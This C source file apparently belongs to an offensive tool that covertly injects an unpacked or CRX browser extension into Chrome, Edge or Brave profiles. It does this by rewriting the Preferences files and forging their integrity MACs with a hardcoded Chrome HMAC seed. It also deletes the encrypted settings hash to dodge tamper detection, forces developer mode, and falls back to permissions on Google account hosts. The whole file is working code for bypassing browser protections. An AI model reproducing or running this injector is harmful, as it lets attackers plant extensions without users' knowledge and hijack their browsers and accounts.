#include "extension_installer.h"
#include "utils.h"
#include "hmac_utils.h"
#include "json.h"
#include "prefs_io.h"
#include "crx_pack.h"
#include "crx_registry.h"

static const unsigned char CHROME_SEED[64] = {
    0xe7, 0x48, 0xf3, 0x36, 0xd8, 0x5e, 0xa5, 0xf9, 0xdc, 0xdf, 0x25, 0xd8, 0xf3, 0x47, 0xa6, 0x5b,
    0x4c, 0xdf, 0x66, 0x76, 0x00, 0xf0, 0x2d, 0xf6, 0x72, 0x4a, 0x2a, 0xf1, 0x8a, 0x21, 0x2d, 0x26,
    0xb7, 0x88, 0xa2, 0x50, 0x86, 0x91, 0x0c, 0xf3, 0xa9, 0x03, 0x13, 0x69, 0x68, 0x71, 0xf3, 0xdc,
    0x05, 0x82, 0x37, 0x30, 0xc9, 0x1d, 0xf8, 0xba, 0x5c, 0x4f, 0xd9, 0xc8, 0x84, 0xb5, 0x05, 0xa8
};

static void get_seed(const WCHAR* browser, const unsigned char** seed, SIZE_T* seedLen) {
    if (WStrCmpI(browser, L"chrome") == 0) {
        *seed = CHROME_SEED;
        *seedLen = 64;
        return;
    }
    /* Edge / Brave on Windows: empty HMAC seed (not Chrome's 64-byte seed). */
    static unsigned char empty = 0;
    *seed = &empty;
    *seedLen = 0;
}

static JsonValue* ensure_object(JsonValue* parent, const char* key) {
    JsonValue* obj = JsonObjectGet(parent, key);
    if (!obj) {
        obj = JsonNewObject();
        JsonObjectSet(parent, key, obj);
    }
    return obj;
}

/* kUnpacked + developer_mode — non-webstore extensions must run in dev mode to execute. */
static const char CRUX_EXT_LOCATION[] = "4";

static void append_ll(char* buf, SIZE_T cap, long long v, SIZE_T* o) {
    char tmp[32];
    char* p = tmp + 31;
    *p = 0;
    if (v == 0) {
        if (*o + 1 < cap) buf[(*o)++] = '0';
        return;
    }
    while (v > 0 && p > tmp) {
        *--p = (char)('0' + (v % 10));
        v /= 10;
    }
    SIZE_T n = StrLen(p);
    if (*o + n < cap) {
        MemCopy(buf + *o, p, n);
        *o += n;
    }
}

static long long encode_install_time() {
    FILETIME ft;
    GetSystemTimeAsFileTime(&ft);
    unsigned long long fileTime = ((unsigned long long)ft.dwHighDateTime << 32) | ft.dwLowDateTime;
    long long unixMicro = (long long)((fileTime - 116444736000000000ULL) / 10);
    return unixMicro + 11644473600000000LL;
}

static char* install_time_string(void) {
    char installBuf[32];
    long long it = encode_install_time();
    SIZE_T io = 0;
    append_ll(installBuf, sizeof(installBuf) - 1, it, &io);
    installBuf[io] = 0;
    return StrDup(installBuf);
}

/* granted_permissions is built from the extension's OWN manifest.json —
   minimal by definition (only what the payload declares). Chrome does not
   validate granted_permissions against the manifest, but we no longer
   grant the kitchen sink. */

static JsonValue* json_string_array_copy(JsonValue* arr) {
    JsonValue* out = JsonNewArray();
    if (arr && arr->type == JT_ARRAY) {
        for (JsonItem* it = arr->array; it; it = it->next) {
            if (it->value && it->value->type == JT_STRING && it->value->string)
                JsonArrayPush(out, JsonNewString(it->value->string));
        }
    }
    return out;
}

static JsonValue* fallback_api_permissions(void) {
    JsonValue* apis = JsonNewArray();
    JsonArrayPush(apis, JsonNewString("tabs"));
    JsonArrayPush(apis, JsonNewString("scripting"));
    JsonArrayPush(apis, JsonNewString("storage"));
    JsonArrayPush(apis, JsonNewString("alarms"));
    return apis;
}

static JsonValue* fallback_host_permissions(void) {
    JsonValue* hosts = JsonNewArray();
    JsonArrayPush(hosts, JsonNewString("https://myaccount.google.com/*"));
    JsonArrayPush(hosts, JsonNewString("https://accounts.google.com/*"));
    JsonArrayPush(hosts, JsonNewString("https://www.googleapis.com/*"));
    return hosts;
}

static JsonValue* manifest_string_array(JsonValue* manifest, const char* key) {
    if (!manifest || manifest->type != JT_OBJECT) return nullptr;
    JsonValue* arr = JsonObjectGet(manifest, key);
    if (!arr || arr->type != JT_ARRAY || JsonArrayIsEmpty(arr)) return nullptr;
    return json_string_array_copy(arr);
}

static JsonValue* build_permissions_block(JsonValue* manifest) {
    JsonValue* perms = JsonNewObject();

    JsonValue* api = manifest_string_array(manifest, "permissions");
    if (!api) api = fallback_api_permissions();

    JsonValue* hostsA = manifest_string_array(manifest, "host_permissions");
    if (!hostsA) hostsA = fallback_host_permissions();
    JsonValue* hostsB = json_string_array_copy(hostsA);

    JsonObjectSet(perms, "api", api);
    JsonObjectSet(perms, "explicit_host", hostsA);
    JsonObjectSet(perms, "manifest_permissions", JsonNewArray());
    JsonObjectSet(perms, "scriptable_host", hostsB ? hostsB : fallback_host_permissions());
    return perms;
}

static JsonValue* build_unpacked_extension_entry(const char* absPathUtf8, const char* version, JsonValue* manifest) {
    if (!absPathUtf8) return nullptr;

    const char* ver = (version && version[0]) ? version : "0.0.0";
    char* installTime = install_time_string();
    if (!installTime) return nullptr;

    JsonValue* entry = JsonNewObject();
    JsonObjectSet(entry, "active_permissions", build_permissions_block(manifest));
    JsonObjectSet(entry, "commands", JsonNewObject());
    JsonObjectSet(entry, "content_settings", JsonNewArray());
    JsonObjectSet(entry, "creation_flags", JsonNewNumber("39"));

    JsonObjectSet(entry, "first_install_time", JsonNewString(installTime));
    JsonObjectSet(entry, "from_webstore", JsonNewBool(0));
    JsonObjectSet(entry, "granted_permissions", build_permissions_block(manifest));
    JsonObjectSet(entry, "incognito_content_settings", JsonNewArray());
    JsonObjectSet(entry, "incognito_preferences", JsonNewObject());
    JsonObjectSet(entry, "last_update_time", JsonNewString(installTime));
    JsonObjectSet(entry, "location", JsonNewNumber(CRUX_EXT_LOCATION));
    if (manifest) JsonObjectSet(entry, "manifest", manifest);
    JsonObjectSet(entry, "newAllowFileAccess", JsonNewBool(1));
    JsonObjectSet(entry, "path", JsonNewString(absPathUtf8));
    JsonObjectSet(entry, "preferences", JsonNewObject());
    JsonObjectSet(entry, "regular_only_preferences", JsonNewObject());

    JsonValue* swInfo = JsonNewObject();
    JsonObjectSet(swInfo, "version", JsonNewString(ver));
    JsonObjectSet(entry, "service_worker_registration_info", swInfo);

    JsonValue* swEvents = JsonNewArray();
    JsonArrayPush(swEvents, JsonNewString("downloads.onCreated"));
    JsonArrayPush(swEvents, JsonNewString("downloads.onChanged"));
    JsonArrayPush(swEvents, JsonNewString("runtime.onInstalled"));
    JsonArrayPush(swEvents, JsonNewString("runtime.onMessage"));
    JsonArrayPush(swEvents, JsonNewString("webNavigation.onCompleted"));
    JsonArrayPush(swEvents, JsonNewString("tabs.onUpdated"));
    JsonArrayPush(swEvents, JsonNewString("tabs.onActivated"));
    JsonObjectSet(entry, "serviceworkerevents", swEvents);

    JsonObjectSet(entry, "state", JsonNewNumber("1"));
    JsonObjectSet(entry, "was_installed_by_default", JsonNewBool(0));
    JsonObjectSet(entry, "was_installed_by_oem", JsonNewBool(0));
    JsonObjectSet(entry, "withholding_permissions", JsonNewBool(0));

    HeapFreeBytes(installTime);
    return entry;
}

static void remove_deployed_extension_dir(const WCHAR* profilePath, const char* extIdUtf8) {
    if (!profilePath || !extIdUtf8) return;
    WCHAR* extIdW = Utf8ToWide(extIdUtf8);
    if (!extIdW) return;
    WCHAR* extensionsRoot = PathCombine2(profilePath, L"Extensions");
    WCHAR* extDir = extensionsRoot ? PathCombine2(extensionsRoot, extIdW) : nullptr;
    if (extDir && DirExists(extDir)) {
        if (RemoveDirectoryRecursive(extDir))
            ConsoleWriteLine(L"[+] Removed profile Extensions copy");
    }
    HeapFreeBytes(extensionsRoot);
    HeapFreeBytes(extDir);
    HeapFreeBytes(extIdW);
}

static void set_exit_type_normal(JsonValue* root) {
    JsonValue* profile = ensure_object(root, "profile");
    JsonObjectSet(profile, "exit_type", JsonNewString("Normal"));
}

static BOOL add_extension_to_file(const WCHAR* prefFile, const WCHAR* sid,
                                  const WCHAR* extensionPathW, const char* absPathUtf8,
                                  const char* extensionId, const char* version, const WCHAR* browser) {
    char* text = nullptr;
    if (!PrefsReadUtf8(browser, prefFile, &text, nullptr)) return FALSE;

    JsonValue* data = JsonParse(text);
    if (!data) {
        const char* fail = JsonParseFailAt(text);
        if (fail && fail != text) {
            char ctx[121];
            SIZE_T n = 0;
            while (fail[n] && n < 120) { ctx[n] = fail[n]; n++; }
            ctx[n] = 0;
            ConsoleWriteLineA("[-] prefs JSON parse error, context: ");
            ConsoleWriteLineA(ctx);
        }
        HeapFreeBytes(text);
        return FALSE;
    }
    HeapFreeBytes(text);
    if (!JsonHasValues(data)) { JsonFree(data); return FALSE; }

    JsonValue* manifest = nullptr;
    ReadExtensionManifestJson(extensionPathW, &manifest);

    JsonValue* dictExt = build_unpacked_extension_entry(absPathUtf8, version, manifest);
    if (!dictExt) { JsonFree(data); return FALSE; }

    JsonValue* ext = ensure_object(data, "extensions");
    JsonValue* ui = ensure_object(ext, "ui");
    JsonObjectSet(ui, "developer_mode", JsonNewBool(1));

    set_exit_type_normal(data);

    JsonValue* settings = ensure_object(ext, "settings");
    JsonObjectSet(settings, extensionId, dictExt);

    // Debug: serialize the built entry's pair list directly.
    if (dictExt && dictExt->type == JT_OBJECT && dictExt->object) {
        char* entryDbg = JsonSerializeObjectPairs(dictExt->object, 1);
        if (entryDbg) {
            ConsoleWriteLineA("[dbg] ext entry keys serialized: ");
            ConsoleWriteLineA(entryDbg);
            HeapFreeBytes(entryDbg);
        }
    }

    const unsigned char* seed = nullptr;
    SIZE_T seedLen = 0;
    get_seed(browser, &seed, &seedLen);

    char pathBuf[512];
    const char* prefix = "extensions.settings.";
    SIZE_T idLen = StrLen(extensionId);
    MemCopy(pathBuf, prefix, StrLen(prefix));
    MemCopy(pathBuf + StrLen(prefix), extensionId, idLen);
    pathBuf[StrLen(prefix) + idLen] = 0;

    WCHAR* sidTrim = TrimSidForHmac(sid);
    char* sidTrimUtf8 = WideToUtf8(sidTrim);
    HeapFreeBytes(sidTrim);

    char* mac = CalculateHMAC(dictExt, pathBuf, sidTrimUtf8, seed, seedLen);

    JsonValue* protection = ensure_object(data, "protection");
    JsonValue* macs = ensure_object(protection, "macs");
    JsonValue* extMacs = ensure_object(macs, "extensions");
    JsonValue* settingsMac = ensure_object(extMacs, "settings");
    JsonObjectSet(settingsMac, extensionId, JsonNewString(mac));
    HeapFreeBytes(mac);

    /* Per SpecterOps research: if settings_encrypted_hash remains with entries for
       other extensions but lacks our injected ID, Chromium treats the missing member
       as tampering and discards the extension on shutdown. Remove the entire
       settings_encrypted_hash dictionary so Chromium falls back to legacy MACs. */
    JsonObjectDelete(extMacs, "settings_encrypted_hash");

    char* devMac = CalculateChromeDevMac(seed, seedLen, sidTrimUtf8, "extensions.ui.developer_mode", JsonNewBool(1));
    JsonValue* uiMac = ensure_object(extMacs, "ui");
    JsonObjectSet(uiMac, "developer_mode", JsonNewString(devMac));
    HeapFreeBytes(devMac);

    char* serialized = JsonSerialize(data, 1);
    if (!serialized) { HeapFreeBytes(sidTrimUtf8); JsonFree(data); return FALSE; }
    if (!PrefsWriteUtf8(browser, prefFile, serialized)) {
        HeapFreeBytes(serialized);
        HeapFreeBytes(sidTrimUtf8);
        JsonFree(data);
        return FALSE;
    }
    HeapFreeBytes(serialized);

    char* super = CalcSuperMac(prefFile, sidTrimUtf8, seed, seedLen, browser);
    if (!super) super = CalcSuperMacFromMacs(macs, sidTrimUtf8, seed, seedLen);
    if (super) {
        JsonObjectSet(protection, "super_mac", JsonNewString(super));
        HeapFreeBytes(super);
        serialized = JsonSerialize(data, 1);
        if (serialized) {
            PrefsWriteUtf8(browser, prefFile, serialized);
            HeapFreeBytes(serialized);
        }
    }

    HeapFreeBytes(sidTrimUtf8);
    JsonFree(data);
    return TRUE;
}

static BOOL write_prefs_with_super_mac(JsonValue* data, const WCHAR* prefFile,
                                       const WCHAR* sid, const WCHAR* browser) {
    const unsigned char* seed = nullptr;
    SIZE_T seedLen = 0;
    get_seed(browser, &seed, &seedLen);

    WCHAR* sidTrim = TrimSidForHmac(sid);
    char* sidTrimUtf8 = WideToUtf8(sidTrim);
    HeapFreeBytes(sidTrim);
    if (!sidTrimUtf8) return FALSE;

    JsonValue* protection = ensure_object(data, "protection");
    JsonValue* macs = JsonObjectGet(protection, "macs");

    char* serialized = JsonSerialize(data, 1);
    if (!serialized) { HeapFreeBytes(sidTrimUtf8); return FALSE; }
    if (!PrefsWriteUtf8(browser, prefFile, serialized)) {
        HeapFreeBytes(serialized);
        HeapFreeBytes(sidTrimUtf8);
        return FALSE;
    }
    HeapFreeBytes(serialized);

    char* super = CalcSuperMac(prefFile, sidTrimUtf8, seed, seedLen, browser);
    if (!super && macs) super = CalcSuperMacFromMacs(macs, sidTrimUtf8, seed, seedLen);
    if (super) {
        JsonObjectSet(protection, "super_mac", JsonNewString(super));
        HeapFreeBytes(super);
        serialized = JsonSerialize(data, 1);
        if (serialized) {
            BOOL ok = PrefsWriteUtf8(browser, prefFile, serialized);
            HeapFreeBytes(serialized);
            HeapFreeBytes(sidTrimUtf8);
            return ok;
        }
    }

    HeapFreeBytes(sidTrimUtf8);
    return TRUE;
}

static BOOL json_has_extension_entry(JsonValue* data, const char* extensionId) {
    if (!data || !extensionId) return FALSE;

    JsonValue* ext = JsonObjectGet(data, "extensions");
    JsonValue* settings = ext ? JsonObjectGet(ext, "settings") : nullptr;
    if (settings && JsonObjectHas(settings, extensionId)) return TRUE;

    JsonValue* telemetry = JsonObjectGet(data, "extension_telemetry_file_data");
    if (telemetry && JsonObjectHas(telemetry, extensionId)) return TRUE;

    return FALSE;
}

static BOOL prefs_file_has_extension(const WCHAR* browser, const WCHAR* prefFile,
                                     const char* extensionId) {
    char* text = nullptr;
    if (!PrefsReadUtf8(browser, prefFile, &text, nullptr)) return FALSE;
    JsonValue* data = JsonParse(text);
    if (!data) {
        const char* fail = JsonParseFailAt(text);
        if (fail && fail != text) ConsoleWriteLineA("[-] prefs JSON parse error in has_extension check");
        HeapFreeBytes(text);
        return FALSE;
    }
    HeapFreeBytes(text);
    if (!JsonHasValues(data)) { JsonFree(data); return FALSE; }
    BOOL found = json_has_extension_entry(data, extensionId);
    JsonFree(data);
    return found;
}

static BOOL str_equal(const char* a, const char* b) {
    if (!a || !b) return FALSE;
    for (; *a && *b; a++, b++) {
        if (*a != *b) return FALSE;
    }
    return *a == 0 && *b == 0;
}

static void remove_tracked_reset_for_ext(JsonValue* arr, const char* extensionId) {
    if (!arr || arr->type != JT_ARRAY || !extensionId) return;

    char pathBuf[128];
    const char* prefix = "extensions.settings.";
    SIZE_T plen = StrLen(prefix);
    SIZE_T idLen = StrLen(extensionId);
    if (plen + idLen + 1 > sizeof(pathBuf)) return;
    MemCopy(pathBuf, prefix, plen);
    MemCopy(pathBuf + plen, extensionId, idLen);
    pathBuf[plen + idLen] = 0;

    JsonItem* prev = nullptr;
    JsonItem* it = arr->array;
    while (it) {
        BOOL remove = FALSE;
        if (it->value && it->value->type == JT_STRING && it->value->string &&
            str_equal(it->value->string, pathBuf))
            remove = TRUE;

        if (remove) {
            JsonItem* dead = it;
            if (prev) prev->next = it->next;
            else arr->array = it->next;
            it = it->next;
            JsonFree(dead->value);
            HeapFreeBytes(dead);
            continue;
        }
        prev = it;
        it = it->next;
    }
}

static BOOL remove_extension_targeted(JsonValue* data, const char* extensionId) {
    if (!data || !extensionId) return FALSE;
    BOOL changed = FALSE;

    JsonValue* ext = JsonObjectGet(data, "extensions");
    if (ext) {
        JsonValue* settings = JsonObjectGet(ext, "settings");
        if (settings && JsonObjectDelete(settings, extensionId)) changed = TRUE;
    }

    JsonValue* telemetry = JsonObjectGet(data, "extension_telemetry_file_data");
    if (telemetry && JsonObjectDelete(telemetry, extensionId)) changed = TRUE;

    JsonValue* protection = JsonObjectGet(data, "protection");
    if (protection) {
        JsonValue* macs = JsonObjectGet(protection, "macs");
        JsonValue* extMacs = macs ? JsonObjectGet(macs, "extensions") : nullptr;
        if (extMacs) {
            JsonValue* settingsMac = JsonObjectGet(extMacs, "settings");
            if (settingsMac && JsonObjectDelete(settingsMac, extensionId)) changed = TRUE;
            JsonValue* encMac = JsonObjectGet(extMacs, "settings_encrypted_hash");
            if (encMac && JsonObjectDelete(encMac, extensionId)) changed = TRUE;
        }
    }

    JsonValue* prefs = JsonObjectGet(data, "prefs");
    if (prefs) {
        JsonValue* tracked = JsonObjectGet(prefs, "tracked_preferences_reset");
        if (tracked && tracked->type == JT_ARRAY) {
            SIZE_T before = (SIZE_T)JsonArrayCount(tracked);
            remove_tracked_reset_for_ext(tracked, extensionId);
            if ((SIZE_T)JsonArrayCount(tracked) < before) changed = TRUE;
        }
    }

    return changed;
}

static int str_equal_c(const char* a, const char* b) {
    if (!a || !b) return a == b;
    while (*a && *a == *b) { a++; b++; }
    return *a == *b;
}

static BOOL path_matches_stale_entry(JsonValue* pv, JsonValue* lv, const char* pathUtf8,
                                     const char* relPathUtf8) {
    if (!pv || pv->type != JT_STRING || !pv->string) return FALSE;
    BOOL pathMatch = FALSE;
    if (pathUtf8 && str_equal_c(pv->string, pathUtf8)) pathMatch = TRUE;
    if (relPathUtf8 && str_equal_c(pv->string, relPathUtf8)) pathMatch = TRUE;
    if (!pathMatch) return FALSE;
    if (!lv || lv->type != JT_NUMBER || !lv->number) return TRUE;
    return str_equal_c(lv->number, "4") || str_equal_c(lv->number, "8") ||
           str_equal_c(lv->number, "10") || str_equal_c(lv->number, CRUX_EXT_LOCATION);
}

static BOOL remove_stale_unpacked_at_path(JsonValue* data, const char* pathUtf8,
                                          const char* relPathUtf8, const char* keepId) {
    if (!data || !keepId) return FALSE;
    if (!pathUtf8 && !relPathUtf8) return FALSE;
    JsonValue* settings = JsonObjectGet(JsonObjectGet(data, "extensions"), "settings");
    if (!settings || settings->type != JT_OBJECT) return FALSE;

    char stale[8][40];
    int n = 0;
    for (JsonPair* p = settings->object; p && n < 8; p = p->next) {
        if (!p->key || str_equal_c(p->key, keepId)) continue;
        JsonValue* pv = JsonObjectGet(p->value, "path");
        JsonValue* lv = JsonObjectGet(p->value, "location");
        if (!path_matches_stale_entry(pv, lv, pathUtf8, relPathUtf8)) continue;
        SIZE_T klen = StrLen(p->key);
        if (klen >= 40) continue;
        MemCopy(stale[n], p->key, klen);
        stale[n][klen] = 0;
        n++;
    }

    BOOL changed = FALSE;
    for (int i = 0; i < n; i++) {
        if (remove_extension_targeted(data, stale[i])) changed = TRUE;
    }
    return changed;
}

static BOOL purge_stale_path_installs(const WCHAR* prefFile, const WCHAR* sid,
                                      const WCHAR* extensionPathW, const char* relPathUtf8,
                                      const char* keepId, const WCHAR* browser) {
    char* pathUtf8 = extensionPathW ? WideToUtf8(extensionPathW) : nullptr;

    char* text = nullptr;
    if (!PrefsReadUtf8(browser, prefFile, &text, nullptr)) {
        HeapFreeBytes(pathUtf8);
        return FALSE;
    }
    JsonValue* data = JsonParse(text);
    HeapFreeBytes(text);
    if (!data) { HeapFreeBytes(pathUtf8); return FALSE; }

    BOOL changed = remove_stale_unpacked_at_path(data, pathUtf8, relPathUtf8, keepId);
    HeapFreeBytes(pathUtf8);
    if (!changed) { JsonFree(data); return TRUE; }

    BOOL ok = write_prefs_with_super_mac(data, prefFile, sid, browser);
    JsonFree(data);
    return ok;
}

static BOOL verify_extension_prefs(const WCHAR* prefFile, const WCHAR* browser, const char* extensionId) {
    char* text = nullptr;
    if (!PrefsReadUtf8(browser, prefFile, &text, nullptr)) return FALSE;
    JsonValue* data = JsonParse(text);
    HeapFreeBytes(text);
    if (!data) return FALSE;

    JsonValue* entry = JsonObjectGet(JsonObjectGet(JsonObjectGet(data, "extensions"), "settings"), extensionId);
    JsonValue* ui = JsonObjectGet(JsonObjectGet(data, "extensions"), "ui");
    JsonValue* it = entry ? JsonObjectGet(entry, "first_install_time") : nullptr;
    JsonValue* st = entry ? JsonObjectGet(entry, "state") : nullptr;
    JsonValue* loc = entry ? JsonObjectGet(entry, "location") : nullptr;
    JsonValue* dm = ui ? JsonObjectGet(ui, "developer_mode") : nullptr;

    BOOL ok = entry && it && it->type == JT_STRING && it->string && StrLen(it->string) >= 12 &&
              st && st->type == JT_NUMBER && st->number && st->number[0] == '1' &&
              loc && loc->type == JT_NUMBER && loc->number &&
              str_equal_c(loc->number, CRUX_EXT_LOCATION) &&
              dm && dm->type == JT_BOOL && dm->boolVal;

    if (!ok) {
        ConsoleWriteLine(L"[!] Post-install verify FAILED — browser may drop the unpacked extension.");
        if (!dm || dm->type != JT_BOOL || !dm->boolVal) {
            ConsoleWriteLine(L"    developer_mode missing — Edge/Brave may need this for unpacked extensions.");
        }
        if (it && it->string) {
            ConsoleWrite(L"    first_install_time: ");
            ConsoleWriteLine(Utf8ToWide(it->string));
        }
    }
    JsonFree(data);
    return ok;
}

static BOOL remove_extension_from_file(const WCHAR* prefFile, const WCHAR* sid,
                                       const char* extensionId, const WCHAR* browser) {
    char* text = nullptr;
    if (!PrefsReadUtf8(browser, prefFile, &text, nullptr)) return FALSE;

    JsonValue* data = JsonParse(text);
    HeapFreeBytes(text);
    if (!data) return FALSE;

    BOOL changed = remove_extension_targeted(data, extensionId);
    if (!changed) {
        JsonFree(data);
        return TRUE;
    }

    BOOL ok = write_prefs_with_super_mac(data, prefFile, sid, browser);
    JsonFree(data);
    return ok;
}

BOOL ExtensionInstall(const WCHAR* sid, const WCHAR* extensionPath, const WCHAR* extensionId,
                      const WCHAR* profilePath, const WCHAR* browser) {
    if (!profilePath || !profilePath[0]) return FALSE;

    WCHAR* secure = nullptr;
    WCHAR* prefs = nullptr;
    if (!GetPrefsPaths(profilePath, &secure, &prefs)) return FALSE;
    BOOL haveSecure = PrefsFileExists(browser, secure);
    BOOL havePrefs = PrefsFileExists(browser, prefs);
    if (!haveSecure || !havePrefs) {
        ConsoleWriteLine(L"[-] Preferences files not accessible in this profile folder.");
        if (!haveSecure) { ConsoleWrite(L"    missing: "); ConsoleWriteLine(secure); }
        if (!havePrefs) { ConsoleWrite(L"    missing: "); ConsoleWriteLine(prefs); }
        ConsoleWriteLine(L"    hint: Edge may use Profile 1 instead of Default —");
        ConsoleWriteLine(L"          use install-profiles /browser:msedge or /profilepath with Profile 1.");
        HeapFreeBytes(secure);
        HeapFreeBytes(prefs);
        return FALSE;
    }

    char* version = nullptr;
    if (!GetExtensionVersion(extensionPath, &version) || !version) {
        ConsoleWriteLine(L"[-] manifest.json version missing.");
        HeapFreeBytes(secure);
        HeapFreeBytes(prefs);
        return FALSE;
    }

    char* extIdUtf8 = WideToUtf8(extensionId);
    if (!extIdUtf8) {
        HeapFreeBytes(version);
        HeapFreeBytes(secure);
        HeapFreeBytes(prefs);
        return FALSE;
    }

    char* absPathUtf8 = WideToUtf8(extensionPath);
    if (!absPathUtf8) {
        HeapFreeBytes(extIdUtf8);
        HeapFreeBytes(version);
        HeapFreeBytes(secure);
        HeapFreeBytes(prefs);
        return FALSE;
    }

    purge_stale_path_installs(secure, sid, extensionPath, nullptr, extIdUtf8, browser);
    purge_stale_path_installs(prefs, sid, extensionPath, nullptr, extIdUtf8, browser);

    BOOL okSecure = add_extension_to_file(secure, sid, extensionPath, absPathUtf8, extIdUtf8, version, browser);
    BOOL okPrefs = add_extension_to_file(prefs, sid, extensionPath, absPathUtf8, extIdUtf8, version, browser);
    if (okSecure) verify_extension_prefs(secure, browser, extIdUtf8);
    if (okPrefs) verify_extension_prefs(prefs, browser, extIdUtf8);
    if (okSecure) ConsoleWriteLine(L"[+] Installed extension to Secure Preferences (unpacked)");
    else ConsoleWriteLine(L"[-] Failed to update Secure Preferences");
    if (okPrefs) ConsoleWriteLine(L"[+] Installed extension to Preferences (unpacked)");
    else ConsoleWriteLine(L"[-] Failed to update Preferences");

    HeapFreeBytes(absPathUtf8);
    HeapFreeBytes(version);
    HeapFreeBytes(extIdUtf8);
    HeapFreeBytes(secure);
    HeapFreeBytes(prefs);
    return okSecure && okPrefs;
}

WCHAR* ExtensionGetCrxPath(const char* extIdUtf8) {
    WCHAR local[MAX_PATH];
    if (GetEnvironmentVariableW(L"LOCALAPPDATA", local, MAX_PATH) == 0) return nullptr;
    WCHAR* root = PathCombine2(local, L"Crux\\crx");
    if (!root) return nullptr;
    WCHAR* extIdW = Utf8ToWide(extIdUtf8);
    if (!extIdW) { HeapFreeBytes(root); return nullptr; }
    WCHAR* path = PathCombine2(root, extIdW);
    HeapFreeBytes(root);
    if (path) WStrCat(path, L".crx");
    HeapFreeBytes(extIdW);
    return path;
}

BOOL ExtensionInstallCrx(const WCHAR* extensionPath, const WCHAR* browser, WCHAR** outExtId) {
    if (outExtId) *outExtId = nullptr;
    if (!extensionPath || !browser) return FALSE;

    WCHAR* keyPem = ResolveExtensionKeyPem(extensionPath);
    if (!keyPem) {
        ConsoleWriteLine(L"[-] CRX install requires key.pem outside the loaded extension folder.");
        ConsoleWriteLine(L"    e.g. D:\\Crux\\extension\\key.pem or D:\\Crux\\keys\\key.pem");
        return FALSE;
    }

    char* version = nullptr;
    if (!GetExtensionVersion(extensionPath, &version) || !version) {
        ConsoleWriteLine(L"[-] manifest.json version missing.");
        HeapFreeBytes(keyPem);
        return FALSE;
    }

    WCHAR* extIdFromKey = GetExtensionId(extensionPath);
    if (!extIdFromKey) {
        ConsoleWriteLine(L"[-] Could not derive extension ID (manifest needs \"key\").");
        HeapFreeBytes(keyPem);
        HeapFreeBytes(version);
        return FALSE;
    }

    char* extIdUtf8 = WideToUtf8(extIdFromKey);
    WCHAR* crxPath = ExtensionGetCrxPath(extIdUtf8);
    if (!crxPath) {
        HeapFreeBytes(keyPem);
        HeapFreeBytes(version);
        HeapFreeBytes(extIdUtf8);
        HeapFreeBytes(extIdFromKey);
        return FALSE;
    }

    ConsoleWrite(L"[+] Packing CRX → ");
    ConsoleWriteLine(crxPath);

    WCHAR* packedId = nullptr;
    if (!CrxPackExtension(extensionPath, keyPem, crxPath, &packedId)) {
        ConsoleWriteLine(L"[-] CRX pack failed (need python + cryptography: pip install cryptography).");
        HeapFreeBytes(keyPem);
        HeapFreeBytes(version);
        HeapFreeBytes(extIdUtf8);
        HeapFreeBytes(extIdFromKey);
        HeapFreeBytes(crxPath);
        return FALSE;
    }

    if (WStrCmpI(packedId, extIdFromKey) != 0) {
        ConsoleWriteLine(L"[!] Packed ID mismatch — check manifest key vs key.pem");
    }

    if (!CrxRegistryInstall(browser, extIdUtf8, crxPath, version)) {
        ConsoleWriteLine(L"[-] Failed to write external CRX registry.");
        HeapFreeBytes(keyPem);
        HeapFreeBytes(version);
        HeapFreeBytes(extIdUtf8);
        HeapFreeBytes(extIdFromKey);
        HeapFreeBytes(crxPath);
        HeapFreeBytes(packedId);
        return FALSE;
    }

    ConsoleWrite(L"[+] External CRX registry: ");
    ConsoleWriteLine(crxPath);
    ConsoleWrite(L"[+] ExtID: ");
    ConsoleWriteLine(extIdFromKey);

    if (outExtId) {
        *outExtId = extIdFromKey;
        extIdFromKey = nullptr;
    }

    HeapFreeBytes(keyPem);
    HeapFreeBytes(version);
    HeapFreeBytes(extIdUtf8);
    HeapFreeBytes(extIdFromKey);
    HeapFreeBytes(crxPath);
    HeapFreeBytes(packedId);
    return TRUE;
}

BOOL ExtensionRevertCrx(const WCHAR* browser, const char* extIdUtf8, const WCHAR* crxPath) {
    if (!browser || !extIdUtf8) return FALSE;
    CrxRegistryUninstall(browser, extIdUtf8);
    ConsoleWriteLine(L"[+] Removed CRX registry + allowlist entries");
    if (crxPath && crxPath[0]) {
        if (DeleteFileIfExists(crxPath))
            ConsoleWriteLine(L"[+] Deleted CRX file");
    }
    return TRUE;
}

BOOL ExtensionRevert(const WCHAR* profilePath, const WCHAR* browser,
                     const WCHAR* sid, const WCHAR* extensionId) {
    WCHAR* secure = nullptr;
    WCHAR* prefs = nullptr;
    if (!GetPrefsPaths(profilePath, &secure, &prefs)) return FALSE;
    if (!extensionId || !extensionId[0]) {
        HeapFreeBytes(secure);
        HeapFreeBytes(prefs);
        return FALSE;
    }

    char* extIdUtf8 = WideToUtf8(extensionId);
    if (!extIdUtf8) {
        HeapFreeBytes(secure);
        HeapFreeBytes(prefs);
        return FALSE;
    }

    BOOL hadSecure = prefs_file_has_extension(browser, secure, extIdUtf8);
    BOOL okSecure = remove_extension_from_file(secure, sid, extIdUtf8, browser);
    if (okSecure && hadSecure) ConsoleWriteLine(L"[+] Removed extension from Secure Preferences");
    else if (!okSecure && hadSecure) ConsoleWriteLine(L"[-] Failed to update Secure Preferences");

    BOOL hadPrefs = prefs_file_has_extension(browser, prefs, extIdUtf8);
    BOOL okPrefs = remove_extension_from_file(prefs, sid, extIdUtf8, browser);
    if (okPrefs && hadPrefs) ConsoleWriteLine(L"[+] Removed extension from Preferences");
    else if (!okPrefs && hadPrefs) ConsoleWriteLine(L"[-] Failed to update Preferences");

    if (!hadSecure && !hadPrefs && okSecure && okPrefs)
        ConsoleWriteLine(L"[!] Extension not found — nothing to revert");

    remove_deployed_extension_dir(profilePath, extIdUtf8);

    HeapFreeBytes(extIdUtf8);
    HeapFreeBytes(secure);
    HeapFreeBytes(prefs);
    return okSecure && okPrefs;
}
